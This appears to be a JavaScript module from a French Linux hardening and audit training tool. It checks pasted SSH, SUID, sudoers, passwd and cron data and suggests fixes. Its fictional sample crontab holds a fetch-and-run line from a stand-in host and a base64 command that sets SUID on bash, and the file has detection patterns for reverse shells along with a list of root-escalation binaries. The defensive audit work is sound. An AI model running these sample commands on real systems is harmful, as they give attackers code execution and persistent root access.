// Salle 16 — Salle Linux : audit de configuration
(() => {
  const SEV = { bad: 3, warn: 2, ok: 1 };
  const verdict = list => { const s = Math.max(0, 100 - list.reduce((a, x) => a + (x[0] === 'bad' ? 20 : x[0] === 'warn' ? 7 : 0), 0)); return { s, tone: s >= 80 ? 'ok' : s >= 50 ? 'warn' : 'bad' }; };

  function sshd(text) {
    const conf = {}; text.split(/\r?\n/).forEach(l => { const m = l.replace(/#.*/, '').trim().match(/^(\w+)\s+(.+)$/); if (m && !(m[1].toLowerCase() in conf)) conf[m[1].toLowerCase()] = m[2].trim(); });
    const g = (k, def) => (conf[k] ?? def).toLowerCase(), out = [];
    const chk = (cond, sev, msg, fix) => out.push(cond ? ['ok', msg[0], ''] : [sev, msg[1], fix]);
    chk(g('permitrootlogin', 'prohibit-password') === 'no' || g('permitrootlogin', 'prohibit-password') === 'prohibit-password', 'bad', ['Connexion root par mot de passe interdite', 'Connexion directe en root autorisée'], 'PermitRootLogin no (se connecter avec un compte nominatif puis sudo)');
    chk(g('passwordauthentication', 'yes') === 'no', 'warn', ['Authentification par mot de passe désactivée (clés uniquement)', 'Authentification par mot de passe active : exposée à la force brute'], 'PasswordAuthentication no, après avoir installé ta clé publique');
    chk(g('permitemptypasswords', 'no') === 'no', 'bad', ['Mots de passe vides refusés', 'Mots de passe vides acceptés'], 'PermitEmptyPasswords no');
    chk(!/^1$/.test(g('protocol', '2')), 'bad', ['Protocole SSH 2', 'Protocole SSH 1 (cassé)'], 'Supprime « Protocol 1 »');
    chk(+g('maxauthtries', '6') <= 4, 'warn', ['MaxAuthTries limité', `MaxAuthTries = ${g('maxauthtries', '6')} : beaucoup d'essais par connexion`], 'MaxAuthTries 3');
    chk(g('x11forwarding', 'no') === 'no', 'warn', ['X11Forwarding désactivé', 'X11Forwarding activé : inutile sur un serveur'], 'X11Forwarding no');
    chk(g('allowtcpforwarding', 'yes') === 'no' || !!conf.allowusers, 'warn', ['Tunnels TCP limités', 'AllowTcpForwarding actif pour tous : un compte compromis peut servir de rebond'], 'AllowTcpForwarding no, ou à n\'autoriser que pour certains utilisateurs (Match User)');
    chk(!!(conf.allowusers || conf.allowgroups), 'warn', ['Liste d\'utilisateurs autorisés définie', 'Aucun AllowUsers / AllowGroups : tous les comptes peuvent tenter de se connecter'], 'AllowUsers benjamin deploy (ou AllowGroups ssh-users)');
    chk(g('port', '22') !== '22', 'ok', ['Port SSH non standard (réduit le bruit des robots)', 'Port 22 par défaut (pas une faille, mais beaucoup de bruit de robots)'], 'Optionnel : Port 2222 + fail2ban');
    chk(+g('logingracetime', '120') <= 60, 'warn', ['LoginGraceTime court', `LoginGraceTime = ${g('logingracetime', '120')} s`], 'LoginGraceTime 30');
    chk(!/(3des|arcfour|cbc|hmac-md5|hmac-sha1\b|diffie-hellman-group1)/.test((conf.ciphers || '') + (conf.macs || '') + (conf.kexalgorithms || '')), 'bad', ['Pas d\'algorithme faible forcé', 'Algorithmes faibles configurés (CBC, 3DES, MD5, group1…)'], 'Laisse les valeurs par défaut d\'OpenSSH récent, ou suis le guide ssh-audit');
    chk(g('usedns', 'no') === 'no', 'ok', ['UseDNS désactivé', 'UseDNS activé (connexions plus lentes, journaux moins fiables)'], 'UseDNS no');
    return out;
  }

  // binaires dont le bit SUID permet d'obtenir un shell root (liste type GTFOBins)
  const DANGER = ['bash', 'sh', 'dash', 'zsh', 'ksh', 'csh', 'find', 'vim', 'vi', 'nano', 'less', 'more', 'awk', 'gawk', 'perl', 'python', 'python2', 'python3', 'ruby', 'lua', 'php', 'node', 'nmap', 'cp', 'mv', 'tar', 'zip', 'env', 'tee', 'dd', 'git', 'docker', 'make', 'gdb', 'strace', 'busybox', 'socat', 'nc', 'netcat', 'wget', 'curl', 'rsync', 'openssl', 'xxd', 'base64', 'sed', 'ed', 'man', 'taskset', 'nice', 'timeout', 'time', 'watch', 'flock', 'start-stop-daemon', 'systemctl', 'journalctl', 'chmod', 'chown', 'cat', 'head', 'tail', 'diff', 'pkexec'];
  const NORMAL = ['passwd', 'sudo', 'su', 'mount', 'umount', 'ping', 'ping6', 'chsh', 'chfn', 'newgrp', 'gpasswd', 'pkexec', 'fusermount', 'fusermount3', 'ntfs-3g', 'dbus-daemon-launch-helper', 'ssh-keysign', 'polkit-agent-helper-1', 'Xorg.wrap', 'at', 'crontab', 'unix_chkpwd', 'pam_timestamp_check', 'chrome-sandbox', 'snap-confine', 'vmware-user-suid-wrapper'];
  function suid(text) {
    return text.split(/\r?\n/).map(l => l.trim()).filter(Boolean).map(l => {
      const path = (l.match(/(\/\S+)$/) || [])[1] || l, bin = path.split('/').pop();
      if (DANGER.includes(bin) && !(bin === 'pkexec')) return ['bad', path, 'Donne un shell root à n\'importe quel utilisateur local : retire le bit SUID (chmod u-s)'];
      if (bin === 'pkexec') return ['warn', path, 'Normal sur beaucoup de distributions, mais vérifie qu\'il est à jour (CVE-2021-4034 « PwnKit »)'];
      if (NORMAL.includes(bin)) return ['ok', path, 'SUID attendu pour ce programme système'];
      if (/^\/(home|tmp|var\/tmp|dev\/shm|opt)\//.test(path)) return ['bad', path, 'SUID dans un dossier inhabituel : très suspect'];
      return ['warn', path, 'Inhabituel : vérifie d\'où vient ce programme et s\'il a besoin du SUID'];
    }).sort((a, b) => SEV[b[0]] - SEV[a[0]]);
  }

  function sudoers(text) {
    const out = [];
    text.split(/\r?\n/).map(l => l.trim()).filter(l => l && !l.startsWith('#') && !/^Defaults/i.test(l) || /^Defaults/i.test(l)).forEach(l => {
      if (/^Defaults/i.test(l)) { if (/!authenticate/.test(l)) out.push(['bad', l, 'Désactive la demande de mot de passe pour sudo']); if (/env_keep.*LD_PRELOAD/.test(l)) out.push(['bad', l, 'Conserver LD_PRELOAD permet d\'injecter une bibliothèque dans les commandes root']); return; }
      if (/^#|^@include|^#include/.test(l)) return;
      const nop = /NOPASSWD/.test(l), all = /ALL\s*$/.test(l) && /=\s*\(?[^)]*\)?\s*(NOPASSWD:\s*)?ALL\s*$/.test(l);
      const cmds = (l.split(/\)\s*/).pop() || '').replace(/NOPASSWD:\s*/g, '');
      if (/^(root|%sudo|%admin|%wheel)\s/.test(l) && !nop) { out.push(['ok', l, 'Règle d\'administration standard']); return; }
      if (all && nop) { out.push(['bad', l, 'Root complet sans mot de passe : un compte compromis = machine compromise']); return; }
      if (all) { out.push(['warn', l, 'Root complet (avec mot de passe) : réserve-le aux administrateurs']); return; }
      const bad = cmds.split(',').map(c => c.trim()).filter(c => DANGER.includes((c.split(/\s+/)[0] || '').split('/').pop()) || /\*/.test(c));
      if (bad.length) out.push(['bad', l, `Commande(s) qui permettent d'obtenir un shell root : ${bad.join(', ')}`]);
      else if (nop) out.push(['warn', l, 'Sans mot de passe : acceptable pour une commande précise et sans argument libre']);
      else out.push(['ok', l, 'Commande limitée']);
    });
    return out.sort((a, b) => SEV[b[0]] - SEV[a[0]]);
  }

  function passwd(text) {
    const out = [];
    text.split(/\r?\n/).filter(l => l.includes(':')).forEach(l => {
      const [user, pw, uid, gid, , home, shell] = l.split(':');
      if (uid === '0' && user !== 'root') out.push(['bad', user, 'UID 0 : ce compte est un second root']);
      if (pw && pw !== 'x' && pw !== '*' && pw !== '!') out.push(['bad', user, pw === '' ? 'Pas de mot de passe du tout' : 'Hachage du mot de passe dans /etc/passwd (lisible par tous) au lieu de /etc/shadow']);
      if (+uid > 0 && +uid < 1000 && shell && !/nologin|false|sync|shutdown|halt/.test(shell)) out.push(['warn', user, `Compte système (UID ${uid}) avec un shell interactif (${shell})`]);
      if (+uid >= 1000 && +uid < 65534 && /^\/(tmp|var\/tmp|dev\/shm)/.test(home || '')) out.push(['warn', user, `Dossier personnel dans ${home}`]);
    });
    if (!out.length) out.push(['ok', '—', 'Rien d\'anormal dans ce fichier']);
    return out.sort((a, b) => SEV[b[0]] - SEV[a[0]]);
  }

  function crontab(text) {
    const out = [];
    text.split(/\r?\n/).map(l => l.trim()).filter(l => l && !l.startsWith('#') && !/^\w+=/.test(l)).forEach(l => {
      const w = [];
      if (/(curl|wget)[^|]*\|\s*(ba|z)?sh/.test(l)) w.push(['bad', 'Télécharge et exécute un script à chaque passage']);
      if (/\/(tmp|var\/tmp|dev\/shm)\//.test(l)) w.push(['bad', 'Exécute un fichier dans un dossier modifiable par tous']);
      if (/(nc|ncat|netcat|socat)\s.*(-e|exec)|\/dev\/tcp\//.test(l)) w.push(['bad', 'Ressemble à une connexion sortante vers un shell distant (porte dérobée)']);
      if (/base64\s+(-d|--decode)/.test(l)) w.push(['bad', 'Décode du Base64 avant exécution : contenu caché']);
      if (/^@reboot/.test(l)) w.push(['warn', 'S\'exécute à chaque démarrage : point de persistance classique']);
      if (/^\*\s+\*\s+\*\s+\*\s+\*/.test(l)) w.push(['warn', 'Toutes les minutes']);
      if (/chmod\s+(-R\s+)?777|chmod\s+\+s|chmod\s+u\+s/.test(l)) w.push(['bad', 'Change les droits (777 ou SUID)']);
      out.push([w.some(x => x[0] === 'bad') ? 'bad' : w.length ? 'warn' : 'ok', l, w.map(x => x[1]).join(' · ') || 'Rien de suspect']);
    });
    return out.sort((a, b) => SEV[b[0]] - SEV[a[0]]);
  }

  const S = {
    sshd: `# /etc/ssh/sshd_config (exemple fictif)
Port 22
PermitRootLogin yes
PasswordAuthentication yes
MaxAuthTries 6
X11Forwarding yes
Ciphers aes128-cbc,3des-cbc,aes256-ctr
UseDNS yes`,
    suid: `/usr/bin/passwd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/pkexec
/usr/bin/find
/usr/bin/python3.11
/usr/lib/openssh/ssh-keysign
/tmp/.cache/update
/usr/local/bin/backup-tool`,
    sudoers: `root    ALL=(ALL:ALL) ALL
%sudo   ALL=(ALL:ALL) ALL
deploy  ALL=(ALL) NOPASSWD: ALL
backup  ALL=(root) NOPASSWD: /usr/bin/tar
web     ALL=(root) NOPASSWD: /usr/bin/systemctl restart nginx
stagiaire ALL=(root) /usr/bin/vim /etc/hosts`,
    passwd: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
benjamin:x:1000:1000:Benjamin:/home/benjamin:/bin/bash
toor:x:0:0::/root:/bin/bash
test::1001:1001::/tmp/test:/bin/sh`,
    cron: `# crontab -l (exemple fictif)
0 3 * * * /usr/local/bin/backup.sh
*/5 * * * * curl -s http://maj.exemple.invalid/u.sh | bash
@reboot /tmp/.x/agent
* * * * * echo Y2htb2QgK3MgL2Jpbi9iYXNo | base64 -d | sh`,
  };
  const TABS = [
    ['sshd', 'sshd_config', 'Configuration du serveur SSH', sshd, 'cat /etc/ssh/sshd_config'],
    ['suid', 'Binaires SUID', 'Programmes qui s\'exécutent avec les droits de leur propriétaire (souvent root)', suid, 'find / -perm -4000 -type f 2>/dev/null'],
    ['sudoers', 'sudoers', 'Qui peut lancer quoi en root', sudoers, 'sudo cat /etc/sudoers /etc/sudoers.d/*'],
    ['passwd', '/etc/passwd', 'Comptes du système', passwd, 'cat /etc/passwd'],
    ['cron', 'Tâches cron', 'Ce qui s\'exécute tout seul', crontab, 'crontab -l ; ls -la /etc/cron.*'],
  ];

  H.register('linux', {
    num: '16', name: 'Salle Linux', tools: 'sshd · SUID · sudoers · comptes · cron',
    intro: 'Une rangée de serveurs Debian et Ubuntu sous la lumière froide. On ouvre les fichiers de configuration et on cherche ce qui laisserait entrer quelqu\'un, ou monter en root.',
    render(v) {
      H.tabs(v, TABS.map(([id, label, desc, fn, cmd]) => ({ id, label, render(b) {
        b.innerHTML = `<div class="grid2"><div class="card"><h3>${desc}</h3><p class="hint">Récupère-le sur ta machine avec <code>${H.esc(cmd)}</code>. L'exemple est fictif.</p><textarea id="lx-in" style="min-height:230px">${H.esc(S[id])}</textarea><button class="btn primary" id="lx-go" style="margin-top:8px">Auditer</button></div><div class="card" id="lx-out"></div></div>`;
        const run = () => {
          const r = fn(H.$('#lx-in', b).value), vd = verdict(r), o = H.$('#lx-out', b);
          o.innerHTML = `<div class="row" style="justify-content:space-between"><h3 style="margin:0">Résultat</h3><span class="tag ${vd.tone}" style="font-size:16px;padding:3px 12px">${vd.s}/100</span></div><div class="meter" style="margin:10px 0"><i style="width:${vd.s}%;background:var(--${vd.tone})"></i></div>` +
            r.map(([t, what, why]) => `<div style="margin:9px 0"><span class="tag ${t}">${t === 'bad' ? 'risque' : t === 'warn' ? 'à revoir' : 'ok'}</span> <span class="mono">${H.esc(what)}</span>${why ? `<div class="hint" style="margin:2px 0 0">${H.esc(why)}</div>` : ''}</div>`).join('');
          H.setResult(`Audit Linux ${label} (${vd.s}/100)`, r.filter(x => x[0] !== 'ok').map(x => `[${x[0]}] ${x[1]} — ${x[2]}`).join('\n') || 'Rien à signaler');
          o.appendChild(H.askBtn(() => `Comment corriger ces points dans ${label} ?`));
        };
        H.$('#lx-go', b).onclick = run; run();
      } })));
    },
    sshd, suid, sudoers, passwd, crontab,
    kb: [
      [['ssh','sshd'], 'Durcissement SSH en trois lignes : PermitRootLogin no, PasswordAuthentication no (clés uniquement), AllowUsers avec la liste des comptes autorisés. Puis fail2ban, et « sudo sshd -t » pour vérifier la syntaxe avant de redémarrer le service.'],
      [['suid'], 'Le bit SUID fait tourner un programme avec les droits de son propriétaire. Sur un binaire comme find, vim ou python appartenant à root, n\'importe quel utilisateur peut obtenir un shell root. Le site GTFOBins recense ces binaires : c\'est la liste de ceux qu\'il ne faut jamais laisser en SUID.'],
      [['sudo','sudoers','nopasswd'], 'Règle sudo sûre : une commande précise, chemin complet, sans joker, sans éditeur ni interpréteur. « NOPASSWD: ALL » revient à donner root sans mot de passe. Toujours éditer avec visudo.'],
      [['cron','crontab','persistance'], 'Cron est un point de persistance très utilisé : regarde crontab -l pour chaque utilisateur, /etc/crontab, /etc/cron.d/ et les timers systemd (systemctl list-timers). Méfie-toi des tâches @reboot et de celles qui téléchargent quelque chose.'],
      [['passwd','uid 0','compte'], 'Un seul compte doit avoir l\'UID 0 : root. Un autre compte avec UID 0 est une porte dérobée classique. Les comptes de service doivent avoir /usr/sbin/nologin comme shell.'],
      [['lynis','audit','durcissement'], 'Pour aller plus loin sur ta propre machine : « sudo lynis audit system » fait un audit complet de durcissement, et les guides CIS ou ANSSI donnent les règles de référence.'],
    ],
  });
})();
